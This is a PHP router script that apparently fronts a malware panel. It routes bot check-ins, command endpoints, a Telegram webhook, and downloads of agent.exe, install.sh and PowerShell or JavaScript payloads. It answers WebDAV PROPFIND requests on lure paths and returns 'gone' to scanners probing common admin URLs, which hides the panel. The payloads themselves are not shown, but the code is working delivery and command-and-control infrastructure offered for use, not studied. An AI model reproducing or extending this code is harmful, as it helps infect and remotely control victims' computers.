<?php
require_once __DIR__ . '/app/config.php';

$uri = urldecode(parse_url($_SERVER['REQUEST_URI'] ?? '/', PHP_URL_PATH) ?: '/');
$slug = trim(DASHBOARD_SLUG, '/');

if (preg_match('#/(dashboard|stats)\.php$#', $uri)
    || preg_match('#^/(wp-admin|wp-login\.php|xmlrpc\.php|phpmyadmin|pma|adminer(?:\.php)?|administrator|server-status|actuator)(/|$)#i', $uri)
    || preg_match('#^/admin(?:\.php)?/?$#i', $uri)) {
    panel_http_gone();
}

if (preg_match('#^/dashboard\.js$#', $uri)) {
    panel_http_gone();
}
if (preg_match('#^/dashboard/app\.js$#', $uri)) {
    $_GET['asset'] = 'js';
    require __DIR__ . '/app/dash_asset.php';
    return true;
}
if (preg_match('#^/dashboard\.css$#', $uri)) {
    panel_http_gone();
}

if (preg_match('#^/' . preg_quote($slug, '#') . '/?$#', $uri)) {
    define('ALLOW_DASHBOARD_ACCESS', true);
    require __DIR__ . '/app/dashboard.php';
    return true;
}

if (preg_match('#^/' . preg_quote($slug, '#') . '/stats/?$#', $uri)) {
    define('ALLOW_STATS_API', true);
    if (!empty($_SERVER['QUERY_STRING'])) {
        parse_str($_SERVER['QUERY_STRING'], $query);
        if (is_array($query)) {
            $_GET = array_merge($_GET ?? [], $query);
        }
    }
    require __DIR__ . '/app/stats.php';
    return true;
}

if (preg_match('#^/tghook/([a-f0-9]{32})/?$#', $uri, $m)) {
    $_GET['secret'] = $m[1];
    require __DIR__ . '/app/tghook.php';
    return true;
}

if (preg_match('#^/([a-zA-Z0-9_-]+)/url(?:\.txt)?/?$#', $uri, $m)) {
    $_GET['stream_path'] = $m[1];
    require __DIR__ . '/app/paste-url.php';
    return true;
}

$mergeQuery = static function (): void {
    if (!empty($_SERVER['QUERY_STRING'])) {
        parse_str($_SERVER['QUERY_STRING'], $query);
        if (is_array($query)) {
            $_GET = array_merge($_GET ?? [], $query);
        }
    }
};

if (preg_match('#^/bot/([a-zA-Z0-9_-]+)/bridge\.txt/?$#', $uri, $m)) {
    $_GET['bot_bridge'] = $m[1];
    $mergeQuery();
    require __DIR__ . '/app/api.php';
    return true;
}

if (preg_match('#^/bot/([a-zA-Z0-9_-]+)/install\.sh/?$#', $uri, $m)) {
    $_GET['bot_install'] = $m[1];
    $mergeQuery();
    require __DIR__ . '/app/api.php';
    return true;
}

if (preg_match('#^/bot/([a-zA-Z0-9_-]+)/bridge-claim/?$#', $uri, $m)) {
    $_GET['bot_bridge_claim'] = $m[1];
    $mergeQuery();
    require __DIR__ . '/app/api.php';
    return true;
}

if (preg_match('#^/bot/([a-zA-Z0-9_-]+)/s/?$#', $uri, $m)) {
    $_GET['bot_sync'] = $m[1];
    $mergeQuery();
    require __DIR__ . '/app/api.php';
    return true;
}

if (preg_match('#^/bot/([a-zA-Z0-9_-]+)/([a-zA-Z0-9]+)/agent\.exe/?$#', $uri, $m)) {
    $_GET['bot_agent_dl'] = $m[1];
    $_GET['o'] = $m[2];
    $mergeQuery();
    require __DIR__ . '/app/api.php';
    return true;
}

if (preg_match('#^/bot/([a-zA-Z0-9_-]+)/agent\.exe/?$#', $uri, $m)) {
    $_GET['bot_agent_dl'] = $m[1];
    $mergeQuery();
    require __DIR__ . '/app/api.php';
    return true;
}

if (preg_match('#^/bot/([a-zA-Z0-9_-]+)/([a-zA-Z0-9]+)(?:\.(?:ps1|js))?/?$#', $uri, $m)) {
    $_GET['bot'] = $m[1];
    $_GET['o'] = $m[2];
    $mergeQuery();
    require __DIR__ . '/app/api.php';
    return true;
}

if (preg_match('#^/bot/([a-zA-Z0-9_-]+)(?:\.(?:ps1|js))?/?$#', $uri, $m)) {
    $_GET['bot'] = $m[1];
    $mergeQuery();
    require __DIR__ . '/app/api.php';
    return true;
}

if (preg_match('#^/(?:hex|security)/([a-zA-Z0-9_-]+)/([a-zA-Z0-9]+)(?:\.(?:ps1|js))?/?$#', $uri, $m)) {
    require_once __DIR__ . '/lib/webdav.php';
    $method = strtoupper($_SERVER['REQUEST_METHOD'] ?? 'GET');
    if ($method === 'OPTIONS') {
        webdav_send_options();
        return true;
    }
    if ($method === 'PROPFIND') {
        webdav_send_propfind(sanitize_stream_path($m[1]));
        return true;
    }
    $_GET['hex'] = $m[1];
    $_GET['stream_path'] = $m[1];
    $_GET['o'] = $m[2];
    $mergeQuery();
    require __DIR__ . '/app/api.php';
    return true;
}

if (preg_match('#^/(?:hex|security)/([a-zA-Z0-9_-]+)(?:\.(?:ps1|js))?/?$#', $uri, $m)) {
    require_once __DIR__ . '/lib/webdav.php';
    $method = strtoupper($_SERVER['REQUEST_METHOD'] ?? 'GET');
    if ($method === 'OPTIONS') {
        webdav_send_options();
        return true;
    }
    if ($method === 'PROPFIND') {
        webdav_send_propfind(sanitize_stream_path($m[1]));
        return true;
    }
    $_GET['hex'] = $m[1];
    $_GET['stream_path'] = $m[1];
    $mergeQuery();
    require __DIR__ . '/app/api.php';
    return true;
}

if (preg_match('#^/x/([a-zA-Z0-9_-]+)/?$#', $uri, $m)) {
    $_GET['x'] = $m[1];
    $_GET['stream_path'] = $m[1];
    $mergeQuery();
    require __DIR__ . '/app/api.php';
    return true;
}

if (preg_match('#^/([a-zA-Z0-9_-]+)/l/?$#', $uri, $m)) {
    $_GET['stream_path'] = $m[1];
    $_GET['l'] = '1';
    $mergeQuery();
    require __DIR__ . '/app/api.php';
    return true;
}

if (preg_match('#^/([a-zA-Z0-9_-]+)/b/?$#', $uri, $m)) {
    $_GET['stream_path'] = $m[1];
    $_GET['b'] = '1';
    $mergeQuery();
    require __DIR__ . '/app/api.php';
    return true;
}

if (preg_match('#^/([a-zA-Z0-9_-]+)/cmd/?$#', $uri, $m)) {
    $_GET['stream_path'] = $m[1];
    $_GET['cmd'] = '1';
    $mergeQuery();
    require __DIR__ . '/app/api.php';
    return true;
}

if (preg_match('#^/ss/([a-fA-F0-9]{8,32})/?$#', $uri, $m)) {
    $_GET['stats_share'] = $m[1];
    $mergeQuery();
    require __DIR__ . '/app/api.php';
    return true;
}

if (preg_match('#^/ba/([a-fA-F0-9]{8,32})/?$#', $uri, $m)) {
    $_GET['agent_share'] = $m[1];
    $mergeQuery();
    require __DIR__ . '/app/api.php';
    return true;
}

if (preg_match('#^/([a-zA-Z0-9_-]+)/stats/?$#', $uri, $m)) {
    $_GET['stream_path'] = $m[1];
    $_GET['stream_stats'] = '1';
    $mergeQuery();
    require __DIR__ . '/app/api.php';
    return true;
}

if (preg_match('#^/([a-zA-Z0-9_-]+)/i/?$#', $uri, $m)) {
    $_GET['stream_path'] = $m[1];
    $_GET['i'] = '1';
    $mergeQuery();
    require __DIR__ . '/app/api.php';
    return true;
}

if (preg_match('#^/l/?$#', $uri)) {
    $_GET['l'] = '1';
    $mergeQuery();
    require __DIR__ . '/app/api.php';
    return true;
}

if (preg_match('#^/b/?$#', $uri)) {
    $_GET['b'] = '1';
    $mergeQuery();
    require __DIR__ . '/app/api.php';
    return true;
}

if (preg_match('#^/cmd/?$#', $uri)) {
    $_GET['cmd'] = '1';
    $mergeQuery();
    require __DIR__ . '/app/api.php';
    return true;
}

if (preg_match('#^/i/?$#', $uri)) {
    $_GET['i'] = '1';
    $mergeQuery();
    require __DIR__ . '/app/api.php';
    return true;
}

if (preg_match('#^/(hz|sz|ur)/?$#', $uri, $m)) {
    $_GET['b'] = $m[1];
    require __DIR__ . '/app/bin_serve.php';
    return true;
}

if (preg_match('#^/p/?$#', $uri)) {
    $mergeQuery();
    require __DIR__ . '/app/p.php';
    return true;
}

if (preg_match('#^/([a-zA-Z0-9_-]+)/([a-fA-F0-9]{6,16})/?$#', $uri, $m)) {
    $reserved = function_exists('bot_reserved_paths') ? bot_reserved_paths() : [];
    if (!in_array(strtolower($m[1]), $reserved, true)) {
        $_GET['hex'] = $m[1];
        $_GET['stream_path'] = $m[1];
        $_GET['o'] = $m[2];
        $mergeQuery();
        require __DIR__ . '/app/api.php';
        return true;
    }
}

if (preg_match('#^/([a-zA-Z0-9_-]+)/api(?:\.js|\.php)?/?$#', $uri, $m)) {
    $_GET['stream_path'] = $m[1];
    $mergeQuery();
    require __DIR__ . '/app/api.php';
    return true;
}

$path = __DIR__ . $uri;

if ($uri === '/' || $uri === '/index.html' || $uri === '/index.php') {
    require __DIR__ . '/app/gate.php';
    return true;
}

if (preg_match('#\.(db|sqlite|sqlite3|bak|old|sql|log|md|bat|ps1|sh)$#i', $uri)
    || preg_match('#^/(tools|lib|deploy|agent|cron|scripts|storage|bin|templates|\.git)(/|$)#', $uri)
    || preg_match('#^/(config|engine|cloak|i18n|totp|geo_update|build_runner|notify_execute|dash_asset|gate)\.php$#', $uri)
) {
    panel_http_gone();
}

if ($uri !== '/' && is_file($path)) {
    return false;
}

if (preg_match('/\.php$/', $uri) && is_file($path)) {
    return false;
}

http_response_code(404);
panel_http_gone();
